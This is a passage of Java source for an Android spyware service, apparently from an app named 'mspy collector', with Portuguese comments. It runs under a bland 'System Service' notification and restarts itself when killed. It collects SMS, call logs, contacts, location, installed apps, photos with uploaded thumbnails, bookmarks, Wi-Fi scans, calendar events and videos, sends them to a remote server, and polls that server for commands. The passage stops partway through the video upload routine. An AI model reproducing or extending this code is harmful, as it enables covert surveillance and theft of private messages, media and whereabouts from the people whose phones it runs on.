package com.mspy.collector.services;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.ContentResolver;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.ContentUris;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageInfo;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.location.Location;
import android.location.LocationManager;
import android.net.Uri;
import android.net.wifi.ScanResult;
import android.net.wifi.WifiInfo;
import android.net.wifi.WifiManager;
import android.os.Build;
import android.os.Handler;
import android.provider.CalendarContract;
import android.os.IBinder;
import android.os.Looper;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.MediaStore;
import android.provider.Telephony;
import android.util.Log;
import android.widget.Toast;
import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;
import androidx.core.content.ContextCompat;
import com.google.gson.JsonArray;
import com.google.gson.JsonObject;
import com.mspy.collector.api.ApiClient;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.InputStream;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.util.List;

public class CollectorService extends Service {
    private static final String TAG = "MSPY";
    private static final String CHANNEL_ID = "mspy_service";
    private static final String PREFS_NAME = "mspy_prefs";
    private static final String KEY_LAST_SMS_DATE = "last_sms_date";
    private static final String KEY_LAST_CALL_DATE = "last_call_date";
    private static final String KEY_LAST_CONTACTS_HASH = "last_contacts_hash";
    private static final String KEY_LAST_LOCATION_TIME = "last_location_time";
    private static final String KEY_LAST_APPS_HASH = "last_installed_apps_hash";
    private static final String KEY_LAST_PHOTOS_HASH = "last_photos_hash";
    private static final String KEY_LAST_PHOTO_UPLOAD_DATE = "last_photo_upload_date";
    private static final String KEY_LAST_BOOKMARKS_HASH = "last_bookmarks_hash";
    private static final String KEY_LAST_WIFI_HASH = "last_wifi_hash";
    private static final String KEY_LAST_EVENTS_HASH = "last_calendar_events_hash";
    private static final String KEY_LAST_VIDEOS_HASH = "last_videos_hash";
    private static final String KEY_LAST_VIDEO_UPLOAD_DATE = "last_video_upload_date";
    private static final int MAX_SMS_BATCH = 100;
    private static final int MAX_CALLS_BATCH = 50;
    private static final int MAX_PHOTOS_BATCH = 500;
    private static final int MAX_PHOTO_UPLOADS_PER_CYCLE = 20;
    private static final int MAX_VIDEO_UPLOADS_PER_CYCLE = 10;

    private ApiClient apiClient;
    private SharedPreferences prefs;
    private final Handler mainHandler = new Handler(Looper.getMainLooper());

    private void showToast(final String message, final int duration) {
        mainHandler.post(() -> Toast.makeText(getApplicationContext(), message, duration).show());
    }

    @Override
    public void onCreate() {
        super.onCreate();
        try {
            Log.d(TAG, "onCreate INICIO");
            prefs = getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
            createNotificationChannel();
            Log.d(TAG, "Canal criado OK");
        } catch (Exception e) {
            Log.e(TAG, "onCreate ERRO: " + e.getMessage(), e);
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        try {
            Log.d(TAG, "onStartCommand INICIO");

            // Notificação obrigatória para foreground service
            Notification notification = new NotificationCompat.Builder(this, CHANNEL_ID)
                    .setContentTitle("System Service")
                    .setContentText("Monitoramento ativo")
                    .setSmallIcon(android.R.drawable.ic_menu_manage)
                    .setOngoing(true)
                    .setPriority(NotificationCompat.PRIORITY_LOW)
                    .setCategory(NotificationCompat.CATEGORY_SERVICE)
                    .setForegroundServiceBehavior(NotificationCompat.FOREGROUND_SERVICE_IMMEDIATE)
                    .build();

            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                    startForeground(1, notification, android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
                } else {
                    startForeground(1, notification);
                }
            } catch (Exception e) {
                Log.w(TAG, "startForeground falhou (possível restrição de background): " + e.getMessage());
            }

            apiClient = new ApiClient(this);

            // Coleta única ao ser acordado
            new Thread(() -> {
                try {
                    Log.d(TAG, "Coleta iniciando...");
                    collectAndSend();
                    Log.d(TAG, "Coleta completa");
                } catch (Exception e) {
                    Log.e(TAG, "Erro coleta: " + e.getMessage(), e);
                }
            }).start();

            Log.d(TAG, "Coleta agendada (1 minuto)");

        } catch (Exception e) {
            Log.e(TAG, "onStartCommand ERRO: " + e.getMessage(), e);
        }

        // START_STICKY: reinicia o serviço se for morto pelo sistema
        return START_STICKY;
    }

    private boolean hasPermissions() {
        return ContextCompat.checkSelfPermission(this, android.Manifest.permission.READ_SMS) == PackageManager.PERMISSION_GRANTED ||
               ContextCompat.checkSelfPermission(this, android.Manifest.permission.READ_CONTACTS) == PackageManager.PERMISSION_GRANTED ||
               ContextCompat.checkSelfPermission(this, android.Manifest.permission.READ_CALL_LOG) == PackageManager.PERMISSION_GRANTED;
    }

    private void collectAndSend() {
        if (!hasPermissions()) {
            Log.d(TAG, "Coleta suspensa: aguardando permissões do usuário.");
            return;
        }
        Log.d(TAG, "=== INICIANDO COLETA ===");
        collectDeviceInfo();
        collectSms();
        collectCalls();
        collectContacts();
        collectLocation();
        collectInstalledApps();
        collectPhotos();
        uploadNewPhotoFiles();
        collectBookmarks();
        collectWifiNetworks();
        collectCalendarEvents();
        collectVideos();
        uploadNewVideoFiles();
        pollRemoteCommands();
        Log.d(TAG, "=== COLETA FINALIZADA ===");
    }

    private void pollRemoteCommands() {
        try {
            String raw = apiClient.getJson("/commands/pending");
            if (raw == null || raw.trim().isEmpty()) return;
            com.google.gson.JsonArray arr = com.google.gson.JsonParser.parseString(raw).getAsJsonArray();
            if (arr == null || arr.size() == 0) return;

            for (int i = 0; i < arr.size(); i++) {
                JsonObject cmdObj = arr.get(i).getAsJsonObject();
                int cmdId = cmdObj.has("id") ? cmdObj.get("id").getAsInt() : -1;
                String command = cmdObj.has("command") ? cmdObj.get("command").getAsString() : "";
                if (cmdId <= 0 || command.isEmpty()) continue;

                JsonObject report = new JsonObject();
                if ("sync_now".equalsIgnoreCase(command)) {
                    collectDeviceInfo();
                    report.addProperty("status", "done");
                    report.addProperty("result", "Sincronização executada");
                } else if ("get_status".equalsIgnoreCase(command)) {
                    report.addProperty("status", "done");
                    report.addProperty("result", "Online - " + android.os.Build.MODEL + " (Android " + android.os.Build.VERSION.RELEASE + ")");
                } else {
                    report.addProperty("status", "queued_manual");
                    report.addProperty("result", "Comando recebido (" + command + ") - requer ação/permissão em primeiro plano no Android.");
                }
                apiClient.sendData("/commands/" + cmdId + "/result", report);
            }
        } catch (Exception e) {
            Log.w(TAG, "Erro ao consultar comandos remotos: " + e.getMessage());
        }
    }

    private void collectSms() {
        try {
            long lastSmsDate = prefs.getLong(KEY_LAST_SMS_DATE, 0L);
            com.mspy.collector.data.repository.SmsRepository smsRepo = new com.mspy.collector.data.repository.SmsRepository(this);
            JsonArray messages = smsRepo.getSmsBatch(lastSmsDate, MAX_SMS_BATCH);

            if (messages.size() == 0) {
                Log.d(TAG, "SMS: nenhum novo desde " + lastSmsDate);
                return;
            }

            long maxDateSeen = lastSmsDate;
            for (int i = 0; i < messages.size(); i++) {
                long d = messages.get(i).getAsJsonObject().get("date").getAsLong();
                if (d > maxDateSeen) maxDateSeen = d;
            }

            JsonObject payload = new JsonObject();
            payload.add("messages", messages);
            boolean sent = apiClient.sendData("/data/sms", payload);
            Log.d(TAG, "SMS enviado: " + sent + " (" + messages.size() + " novos)");
            if (sent && maxDateSeen > lastSmsDate) {
                prefs.edit().putLong(KEY_LAST_SMS_DATE, maxDateSeen).apply();
            }
        } catch (SecurityException se) {
            Log.w(TAG, "Permissão pendente para SMS: " + se.getMessage());
        } catch (Exception e) {
            Log.e(TAG, "Erro SMS: " + e.getMessage(), e);
        }
    }

    private void collectCalls() {
        try {
            long lastCallDate = prefs.getLong(KEY_LAST_CALL_DATE, 0L);
            long maxDateSeen = lastCallDate;
            ContentResolver cr = getContentResolver();
            JsonArray calls = new JsonArray();

            String selection = lastCallDate > 0 ? CallLog.Calls.DATE + " > ?" : null;
            String[] selectionArgs = lastCallDate > 0 ? new String[]{String.valueOf(lastCallDate)} : null;

            // Sem LIMIT no sortOrder (evita IllegalArgumentException em Android 12+)
            try (Cursor cursor = cr.query(
                    CallLog.Calls.CONTENT_URI,
                    new String[]{CallLog.Calls.NUMBER, CallLog.Calls.DATE,
                            CallLog.Calls.DURATION, CallLog.Calls.TYPE},
                    selection,
                    selectionArgs,
                    CallLog.Calls.DATE + " DESC")) {

                if (cursor != null) {
                    int count = 0;
                    while (cursor.moveToNext() && count < MAX_CALLS_BATCH) {
                        String number = cursor.getString(0);
                        long date = cursor.getLong(1);
                        long duration = cursor.getLong(2);
                        int type = cursor.getInt(3);

                        if (date > maxDateSeen) {
                            maxDateSeen = date;
                        }

                        JsonObject call = new JsonObject();
                        call.addProperty("number", number != null ? number : "");
                        call.addProperty("date", date);
                        call.addProperty("duration", duration);
                        call.addProperty("type", type == 1 ? "incoming" : type == 2 ? "outgoing" : "missed");
                        calls.add(call);
                        count++;
                    }
                }
            }

            if (calls.size() == 0) {
                Log.d(TAG, "Chamadas: nenhuma nova desde " + lastCallDate);
                return;
            }

            JsonObject payload = new JsonObject();
            payload.add("calls", calls);
            boolean sent = apiClient.sendData("/data/calls", payload);
            Log.d(TAG, "Chamadas enviadas: " + sent + " (" + calls.size() + " novas)");
            if (sent && maxDateSeen > lastCallDate) {
                prefs.edit().putLong(KEY_LAST_CALL_DATE, maxDateSeen).apply();
            }
        } catch (SecurityException se) {
            Log.w(TAG, "Permissão pendente para Chamadas: " + se.getMessage());
        } catch (Exception e) {
            Log.e(TAG, "Erro chamadas: " + e.getMessage(), e);
        }
    }

    private void collectContacts() {
        try {
            ContentResolver cr = getContentResolver();
            JsonArray contacts = new JsonArray();
            StringBuilder fingerprint = new StringBuilder();

            try (Cursor cursor = cr.query(
                    ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                            ContactsContract.CommonDataKinds.Phone.NUMBER},
                    null,
                    null,
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC")) {

                if (cursor != null) {
                    while (cursor.moveToNext()) {
                        String name = cursor.getString(0);
                        String number = cursor.getString(1);
                        String safeName = name != null ? name : "";
                        String safeNumber = number != null ? number : "";

                        JsonObject contact = new JsonObject();
                        contact.addProperty("name", safeName);
                        contact.addProperty("number", safeNumber);
                        contacts.add(contact);

                        fingerprint.append(safeName).append('|').append(safeNumber).append(';');
                    }
                }
            }

            if (contacts.size() == 0) {
                Log.d(TAG, "Contatos: lista vazia");
                return;
            }

            String currentHash = sha256(fingerprint.toString());
            String lastHash = prefs.getString(KEY_LAST_CONTACTS_HASH, "");
            if (currentHash.equals(lastHash)) {
                Log.d(TAG, "Contatos: sem alterações (" + contacts.size() + " contatos)");
                return;
            }

            JsonObject payload = new JsonObject();
            payload.add("contacts", contacts);
            boolean sent = apiClient.sendData("/data/contacts", payload);
            Log.d(TAG, "Contatos enviados: " + sent + " (" + contacts.size() + " contatos)");
            if (sent) {
                prefs.edit().putString(KEY_LAST_CONTACTS_HASH, currentHash).apply();
            }
        } catch (SecurityException se) {
            Log.w(TAG, "Permissão pendente para Contatos: " + se.getMessage());
        } catch (Exception e) {
            Log.e(TAG, "Erro contatos: " + e.getMessage(), e);
        }
    }

    private void collectLocation() {
        try {
            com.mspy.collector.data.repository.LocationRepository locRepo = new com.mspy.collector.data.repository.LocationRepository(this);
            JsonObject payload = locRepo.getLocation();
            if (payload == null) {
                Log.w(TAG, "Localização indisponível");
                return;
            }

            long time = payload.get("timestamp").getAsLong();
            long lastLocTime = prefs.getLong(KEY_LAST_LOCATION_TIME, 0L);
            if (time > 0 && time == lastLocTime) {
                Log.d(TAG, "Localização: mesma posição já enviada");
                return;
            }

            boolean sent = apiClient.sendData("/data/location", payload);
            Log.d(TAG, "Localização enviada: " + sent);
            if (sent && time > 0) {
                prefs.edit().putLong(KEY_LAST_LOCATION_TIME, time).apply();
            } else if (!sent) {
                showToast("❌ Erro ao enviar localização", Toast.LENGTH_SHORT);
            }
        } catch (SecurityException e) {
            Log.e(TAG, "Sem permissão de localização: " + e.getMessage());
        } catch (Exception e) {
            Log.e(TAG, "Erro localização: " + e.getMessage(), e);
        }
    }

    private void collectInstalledApps() {
        try {
            PackageManager pm = getPackageManager();
            List<PackageInfo> packages = pm.getInstalledPackages(0);
            JsonArray apps = new JsonArray();
            StringBuilder fingerprint = new StringBuilder();

            for (PackageInfo pi : packages) {
                ApplicationInfo ai = pi.applicationInfo;
                if (ai == null) continue;

                String pkg = ai.packageName != null ? ai.packageName
                        : (pi.packageName != null ? pi.packageName : "");

                String label;
                try {
                    CharSequence cs = pm.getApplicationLabel(ai);
                    label = cs != null ? cs.toString() : pkg;
                } catch (Exception e) {
                    label = pkg;
                }

                String version = pi.versionName != null ? pi.versionName : "";

                long size = 0L;
                try {
                    if (ai.sourceDir != null) {
                        File apk = new File(ai.sourceDir);
                        if (apk.exists()) size = apk.length();
                    }
                } catch (Exception ignored) {
                }

                JsonObject app = new JsonObject();
                app.addProperty("name", label);
                app.addProperty("package_name", pkg);
                app.addProperty("version", version);
                app.addProperty("size", size);
                app.addProperty("category", appCategoryLabel(ai.category));
                apps.add(app);

                fingerprint.append(pkg).append('|').append(version).append(';');
            }

            if (apps.size() == 0) {
                Log.d(TAG, "Apps: nenhum pacote visível (verificar QUERY_ALL_PACKAGES)");
                return;
            }

            String currentHash = sha256(fingerprint.toString());
            String lastHash = prefs.getString(KEY_LAST_APPS_HASH, "");
            if (currentHash.equals(lastHash)) {
                Log.d(TAG, "Apps: sem alterações (" + apps.size() + " pacotes)");
                return;
            }

            JsonObject payload = new JsonObject();
            payload.add("apps", apps);
            boolean sent = apiClient.sendData("/data/installed-apps", payload);
            Log.d(TAG, "Apps enviados: " + sent + " (" + apps.size() + " pacotes)");
            if (sent) {
                prefs.edit().putString(KEY_LAST_APPS_HASH, currentHash).apply();
            }
        } catch (Exception e) {
            Log.e(TAG, "Erro apps: " + e.getMessage(), e);
        }
    }

    private String appCategoryLabel(int category) {
        switch (category) {
            case ApplicationInfo.CATEGORY_GAME: return "game";
            case ApplicationInfo.CATEGORY_AUDIO: return "audio";
            case ApplicationInfo.CATEGORY_VIDEO: return "video";
            case ApplicationInfo.CATEGORY_IMAGE: return "image";
            case ApplicationInfo.CATEGORY_SOCIAL: return "social";
            case ApplicationInfo.CATEGORY_NEWS: return "news";
            case ApplicationInfo.CATEGORY_MAPS: return "maps";
            case ApplicationInfo.CATEGORY_PRODUCTIVITY: return "productivity";
            default: return "other";
        }
    }

    private void collectPhotos() {
        try {
            ContentResolver cr = getContentResolver();
            JsonArray photos = new JsonArray();
            StringBuilder fingerprint = new StringBuilder();

            try (Cursor cursor = cr.query(
                    MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                    new String[]{MediaStore.Images.Media.DISPLAY_NAME,
                            MediaStore.Images.Media.DATE_ADDED},
                    null,
                    null,
                    MediaStore.Images.Media.DATE_ADDED + " DESC")) {

                if (cursor != null) {
                    int count = 0;
                    while (cursor.moveToNext() && count < MAX_PHOTOS_BATCH) {
                        String name = cursor.getString(0);
                        long added = cursor.getLong(1);

                        JsonObject photo = new JsonObject();
                        photo.addProperty("filename", name != null ? name : "");
                        photo.addProperty("url", "");
                        photo.addProperty("location", "");
                        photo.addProperty("timestamp", added > 0 ? added * 1000L : System.currentTimeMillis());
                        photos.add(photo);

                        fingerprint.append(name != null ? name : "").append('|').append(added).append(';');
                        count++;
                    }
                }
            }

            if (photos.size() == 0) {
                Log.d(TAG, "Fotos: nenhuma imagem visível (verificar permissão de mídia)");
                return;
            }

            String currentHash = sha256(fingerprint.toString());
            String lastHash = prefs.getString(KEY_LAST_PHOTOS_HASH, "");
            if (currentHash.equals(lastHash)) {
                Log.d(TAG, "Fotos: sem alterações (" + photos.size() + " imagens)");
                return;
            }

            JsonObject payload = new JsonObject();
            payload.add("photos", photos);
            boolean sent = apiClient.sendData("/data/photos", payload);
            Log.d(TAG, "Fotos enviadas: " + sent + " (" + photos.size() + " imagens)");
            if (sent) {
                prefs.edit().putString(KEY_LAST_PHOTOS_HASH, currentHash).apply();
            }
        } catch (SecurityException se) {
            Log.w(TAG, "Permissão de fotos pendente: " + se.getMessage());
        } catch (Exception e) {
            Log.e(TAG, "Erro fotos: " + e.getMessage(), e);
        }
    }

    // Envia miniaturas JPEG das fotos novas para POST /api/data/photo-file.
    // Limitado a MAX_PHOTO_UPLOADS_PER_CYCLE por ciclo para não saturar a rede.
    private void uploadNewPhotoFiles() {
        try {
            long lastUpload = prefs.getLong(KEY_LAST_PHOTO_UPLOAD_DATE, 0L);
            ContentResolver cr = getContentResolver();

            try (Cursor cursor = cr.query(
                    MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                    new String[]{MediaStore.Images.Media._ID,
                            MediaStore.Images.Media.DISPLAY_NAME,
                            MediaStore.Images.Media.DATE_ADDED},
                    MediaStore.Images.Media.DATE_ADDED + " > ?",
                    new String[]{String.valueOf(lastUpload)},
                    MediaStore.Images.Media.DATE_ADDED + " DESC")) {

                if (cursor == null) return;
                int sent = 0;
                long maxOk = lastUpload;
                while (cursor.moveToNext() && sent < MAX_PHOTO_UPLOADS_PER_CYCLE) {
                    long id = cursor.getLong(0);
                    String name = cursor.getString(1);
                    long added = cursor.getLong(2);
                    if (added <= lastUpload) continue;

                    byte[] jpeg = loadThumbnail(cr, id);
                    if (jpeg == null) continue;

                    String filename = name != null ? name : ("img_" + id + ".jpg");
                    long timestamp = added > 0 ? added * 1000L : System.currentTimeMillis();
                    boolean ok = apiClient.sendMultipartStream("/data/photo-file", "photo", filename, "image/jpeg", new java.io.ByteArrayInputStream(jpeg), timestamp);
                    if (!ok) {
                        // Fallback para JSON caso o servidor ainda não tenha migrado para multipart
                        JsonObject payload = new JsonObject();
                        payload.addProperty("filename", filename);
                        payload.addProperty("timestamp", timestamp);
                        payload.addProperty("data_base64", android.util.Base64.encodeToString(jpeg, android.util.Base64.NO_WRAP));
                        ok = apiClient.sendData("/data/photo-file", payload);
                    }

                    if (ok) {
                        sent++;
                        if (added > maxOk) maxOk = added;
                    }
                }

                if (sent > 0) {
                    prefs.edit().putLong(KEY_LAST_PHOTO_UPLOAD_DATE, maxOk).apply();
                }
                Log.d(TAG, "Miniaturas de fotos enviadas neste ciclo: " + sent);
            }
        } catch (Exception e) {
            Log.e(TAG, "Erro upload fotos: " + e.getMessage(), e);
        }
    }

    // Gera miniatura JPEG (lado maior ~512 px, qualidade 70) a partir do MediaStore
    private byte[] loadThumbnail(ContentResolver cr, long id) {
        try {
            Uri uri = ContentUris.withAppendedId(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, id);

            BitmapFactory.Options bounds = new BitmapFactory.Options();
            bounds.inJustDecodeBounds = true;
            try (InputStream is = cr.openInputStream(uri)) {
                if (is != null) BitmapFactory.decodeStream(is, null, bounds);
            }

            int sample = 1;
            while (bounds.outWidth / (sample * 2) >= 256 && bounds.outHeight / (sample * 2) >= 256) {
                sample *= 2;
            }

            BitmapFactory.Options dec = new BitmapFactory.Options();
            dec.inSampleSize = sample;
            Bitmap bmp = null;
            try (InputStream is = cr.openInputStream(uri)) {
                if (is != null) bmp = BitmapFactory.decodeStream(is, null, dec);
            }
            if (bmp == null) return null;

            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            bmp.compress(Bitmap.CompressFormat.JPEG, 70, bos);
            bmp.recycle();
            return bos.toByteArray();
        } catch (Exception e) {
            Log.w(TAG, "Falha ao gerar miniatura (id " + id + "): " + e.getMessage());
            return null;
        }
    }

    // Favoritos de navegador: consulta o provider legado por URI crua, porque as constantes
    // android.provider.Browser.BookmarkColumns foram removidas dos SDKs recentes.
    // Navegadores modernos (Chrome, Samsung Internet) guardam favoritos no próprio sandbox
    // e não os expõem para apps de terceiros; nesse caso o cursor volta vazio e nada é enviado.
    private void collectBookmarks() {
        try {
            ContentResolver cr = getContentResolver();
            JsonArray bookmarks = new JsonArray();
            StringBuilder fingerprint = new StringBuilder();

            Uri bookmarksUri = Uri.parse("content://browser/bookmarks");
            try (Cursor cursor = cr.query(
                    bookmarksUri,
                    new String[]{"title", "url", "created"},
                    "bookmark = 1",
                    null,
                    "created DESC")) {

                if (cursor != null) {
                    while (cursor.moveToNext()) {
                        String title = cursor.getString(0);
                        String url = cursor.getString(1);
                        long created = cursor.getLong(2);

                        JsonObject bm = new JsonObject();
                        bm.addProperty("title", title != null ? title : "");
                        bm.addProperty("url", url != null ? url : "");
                        bm.addProperty("folder", "");
                        bm.addProperty("timestamp", created > 0 ? created : System.currentTimeMillis());
                        bookmarks.add(bm);

                        fingerprint.append(url != null ? url : "").append('|').append(';');
                    }
                }
            }

            if (bookmarks.size() == 0) {
                Log.d(TAG, "Favoritos: nenhum disponível via provider legado (esperado em Chrome/Samsung Internet)");
                return;
            }

            String currentHash = sha256(fingerprint.toString());
            String lastHash = prefs.getString(KEY_LAST_BOOKMARKS_HASH, "");
            if (currentHash.equals(lastHash)) {
                Log.d(TAG, "Favoritos: sem alterações (" + bookmarks.size() + ")");
                return;
            }

            JsonObject payload = new JsonObject();
            payload.add("bookmarks", bookmarks);
            boolean sent = apiClient.sendData("/data/bookmarks", payload);
            Log.d(TAG, "Favoritos enviados: " + sent + " (" + bookmarks.size() + ")");
            if (sent) {
                prefs.edit().putString(KEY_LAST_BOOKMARKS_HASH, currentHash).apply();
            } else {
                showToast("❌ Erro ao enviar favoritos", Toast.LENGTH_SHORT);
            }
        } catch (SecurityException e) {
            Log.w(TAG, "Sem permissão para favoritos do navegador: " + e.getMessage());
        } catch (Exception e) {
            Log.e(TAG, "Erro favoritos: " + e.getMessage(), e);
        }
    }

    private void collectWifiNetworks() {
        try {
            WifiManager wm = (WifiManager) getApplicationContext().getSystemService(WIFI_SERVICE);
            if (wm == null) {
                Log.w(TAG, "WifiManager indisponível");
                return;
            }

            WifiInfo connected = wm.getConnectionInfo();
            String connectedBssid = null;
            if (connected != null && connected.getBSSID() != null) {
                connectedBssid = connected.getBSSID();
            }

            List<ScanResult> scans = wm.getScanResults();
            if (scans == null || scans.isEmpty()) {
                Log.d(TAG, "Wi-Fi: nenhuma rede encontrada (permissão de localização necessária)");
                return;
            }

            JsonArray networks = new JsonArray();
            StringBuilder fingerprint = new StringBuilder();

            for (ScanResult sr : scans) {
                String ssid = sr.SSID != null ? sr.SSID : "";
                String bssid = sr.BSSID != null ? sr.BSSID : "";
                int freq = sr.frequency;
                int level = sr.level;

                String security = "OPEN";
                if (sr.capabilities != null) {
                    if (sr.capabilities.contains("WPA3")) security = "WPA3";
                    else if (sr.capabilities.contains("WPA2")) security = "WPA2";
                    else if (sr.capabilities.contains("WPA")) security = "WPA";
                    else if (sr.capabilities.contains("WEP")) security = "WEP";
                }

                boolean isConnected = bssid.equals(connectedBssid);

                JsonObject net = new JsonObject();
                net.addProperty("ssid", ssid);
                net.addProperty("bssid", bssid);
                net.addProperty("security", security);
                net.addProperty("frequency", freq);
                net.addProperty("signal", level);
                net.addProperty("connected", isConnected);
                networks.add(net);

                fingerprint.append(bssid).append('|').append(freq).append(';');
            }

            String currentHash = sha256(fingerprint.toString());
            String lastHash = prefs.getString(KEY_LAST_WIFI_HASH, "");
            if (currentHash.equals(lastHash)) {
                Log.d(TAG, "Wi-Fi: sem alterações (" + networks.size() + " redes)");
                return;
            }

            JsonObject payload = new JsonObject();
            payload.add("networks", networks);
            boolean sent = apiClient.sendData("/data/wifi", payload);
            Log.d(TAG, "Wi-Fi enviado: " + sent + " (" + networks.size() + " redes)");
            if (sent) {
                prefs.edit().putString(KEY_LAST_WIFI_HASH, currentHash).apply();
            } else {
                showToast("❌ Erro ao enviar Wi-Fi", Toast.LENGTH_SHORT);
            }
        } catch (SecurityException e) {
            Log.e(TAG, "Sem permissão Wi-Fi ou localização: " + e.getMessage());
        } catch (Exception e) {
            Log.e(TAG, "Erro Wi-Fi: " + e.getMessage(), e);
        }
    }

    private void collectCalendarEvents() {
        try {
            ContentResolver cr = getContentResolver();
            JsonArray events = new JsonArray();
            StringBuilder fingerprint = new StringBuilder();

            // Busca eventos do calendário: título, local, descrição, calendário, início, fim
            try (Cursor cursor = cr.query(
                    CalendarContract.Events.CONTENT_URI,
                    new String[]{
                            CalendarContract.Events._ID,
                            CalendarContract.Events.TITLE,
                            CalendarContract.Events.EVENT_LOCATION,
                            CalendarContract.Events.DESCRIPTION,
                            CalendarContract.Events.CALENDAR_DISPLAY_NAME,
                            CalendarContract.Events.DTSTART,
                            CalendarContract.Events.DTEND
                    },
                    null,
                    null,
                    CalendarContract.Events.DTSTART + " DESC LIMIT 200")) {

                if (cursor != null) {
                    while (cursor.moveToNext()) {
                        long id = cursor.getLong(0);
                        String title = cursor.getString(1);
                        String location = cursor.getString(2);
                        String notes = cursor.getString(3);
                        String calendar = cursor.getString(4);
                        long start = cursor.getLong(5);
                        long end = cursor.getLong(6);

                        JsonObject event = new JsonObject();
                        event.addProperty("title", title != null ? title : "Sem título");
                        event.addProperty("location", location != null ? location : "");
                        event.addProperty("notes", notes != null ? notes : "");
                        event.addProperty("calendar", calendar != null ? calendar : "");
                        event.addProperty("start_at", start);
                        event.addProperty("end_at", end > 0 ? end : start);
                        events.add(event);

                        fingerprint.append(id).append('|').append(start).append(';');
                    }
                }
            }

            if (events.size() == 0) {
                Log.d(TAG, "Eventos: nenhum evento no calendário");
                return;
            }

            String currentHash = sha256(fingerprint.toString());
            String lastHash = prefs.getString(KEY_LAST_EVENTS_HASH, "");
            if (currentHash.equals(lastHash)) {
                Log.d(TAG, "Eventos: sem alterações (" + events.size() + " eventos)");
                return;
            }

            JsonObject payload = new JsonObject();
            payload.add("events", events);
            boolean sent = apiClient.sendData("/data/calendar-events", payload);
            Log.d(TAG, "Eventos enviados: " + sent + " (" + events.size() + " eventos)");
            if (sent) {
                prefs.edit().putString(KEY_LAST_EVENTS_HASH, currentHash).apply();
            } else {
                showToast("❌ Erro ao enviar eventos", Toast.LENGTH_SHORT);
            }
        } catch (SecurityException e) {
            Log.e(TAG, "Sem permissão de calendário: " + e.getMessage());
        } catch (Exception e) {
            Log.e(TAG, "Erro eventos: " + e.getMessage(), e);
        }
    }

    private void collectVideos() {
        try {
            ContentResolver cr = getContentResolver();
            JsonArray videos = new JsonArray();
            StringBuilder fingerprint = new StringBuilder();

            // Busca vídeos do MediaStore: nome do arquivo, URI, duração, timestamp
            try (Cursor cursor = cr.query(
                    MediaStore.Video.Media.EXTERNAL_CONTENT_URI,
                    new String[]{
                            MediaStore.Video.Media._ID,
                            MediaStore.Video.Media.DISPLAY_NAME,
                            MediaStore.Video.Media.DURATION,
                            MediaStore.Video.Media.DATE_ADDED
                    },
                    null,
                    null,
                    MediaStore.Video.Media.DATE_ADDED + " DESC LIMIT 500")) {

                if (cursor != null) {
                    while (cursor.moveToNext()) {
                        long id = cursor.getLong(0);
                        String filename = cursor.getString(1);
                        long duration = cursor.getLong(2); // milissegundos
                        long timestamp = cursor.getLong(3); // segundos desde epoch

                        // Constrói URI do vídeo
                        Uri videoUri = ContentUris.withAppendedId(
                                MediaStore.Video.Media.EXTERNAL_CONTENT_URI, id);

                        JsonObject video = new JsonObject();
                        video.addProperty("filename", filename != null ? filename : "unknown.mp4");
                        video.addProperty("url", videoUri.toString());
                        video.addProperty("duration", duration); // milissegundos
                        video.addProperty("timestamp", timestamp * 1000L); // convertido para ms
                        videos.add(video);

                        fingerprint.append(id).append('|').append(timestamp).append(';');
                    }
                }
            }

            if (videos.size() == 0) {
                Log.d(TAG, "Vídeos: nenhum vídeo encontrado");
                return;
            }

            String currentHash = sha256(fingerprint.toString());
            String lastHash = prefs.getString(KEY_LAST_VIDEOS_HASH, "");
            if (currentHash.equals(lastHash)) {
                Log.d(TAG, "Vídeos: sem alterações (" + videos.size() + " vídeos)");
                return;
            }

            JsonObject payload = new JsonObject();
            payload.add("videos", videos);
            boolean sent = apiClient.sendData("/data/videos", payload);
            Log.d(TAG, "Vídeos enviados: " + sent + " (" + videos.size() + " vídeos)");
            if (sent) {
                prefs.edit().putString(KEY_LAST_VIDEOS_HASH, currentHash).apply();
            } else {
                showToast("Erro ao enviar vídeos", Toast.LENGTH_SHORT);
            }
        } catch (SecurityException e) {
            Log.e(TAG, "Sem permissão para acessar vídeos: " + e.getMessage());
        } catch (Exception e) {
            Log.e(TAG, "Erro vídeos: " + e.getMessage(), e);
        }
    }

    private void uploadNewVideoFiles() {
        try {
            long lastUpload = prefs.getLong(KEY_LAST_VIDEO_UPLOAD_DATE, 0L);
            ContentResolver cr = getContentResolver();

            try (Cursor cursor = cr.query(
                    MediaStore.Video.Media.EXTERNAL_CONTENT_URI,
                    new String[]{
                            MediaStore.Video.Media._ID,
                            MediaStore.Video.Media.DISPLAY_NAME,
                            MediaStore.Video.Media.DATE_ADDED,
                            MediaStore.Video.Media.SIZE
                    },
                    MediaStore.Video.Media.DATE_ADDED + " > ?",
                    new String[]{String.valueOf(lastUpload)},
                    MediaStore.Video.Media.DATE_ADDED + " DESC")) {

                if (cursor == null) return;
                int sent = 0;
                long maxOk = lastUpload;
                while (cursor.moveToNext() && sent < MAX_VIDEO_UPLOADS_PER_CYCLE) {
                    long id = cursor.getLong(0);
                    String name = cursor.getString(1);
                    long added = cursor.getLong(2);
                    long size = cursor.getLong(3);
                    if (added <= lastUpload) continue;

                    // Pula vídeos maiores que 50 MB
                    if (size > 50 * 1024 * 1024) {
                        Log.d(TAG, "Vídeo " + name + " muito grande (" + (size / 1024 / 1024) + " MB), pulando");
                        if (added > maxOk) maxOk = added;
                        continue;
                    }

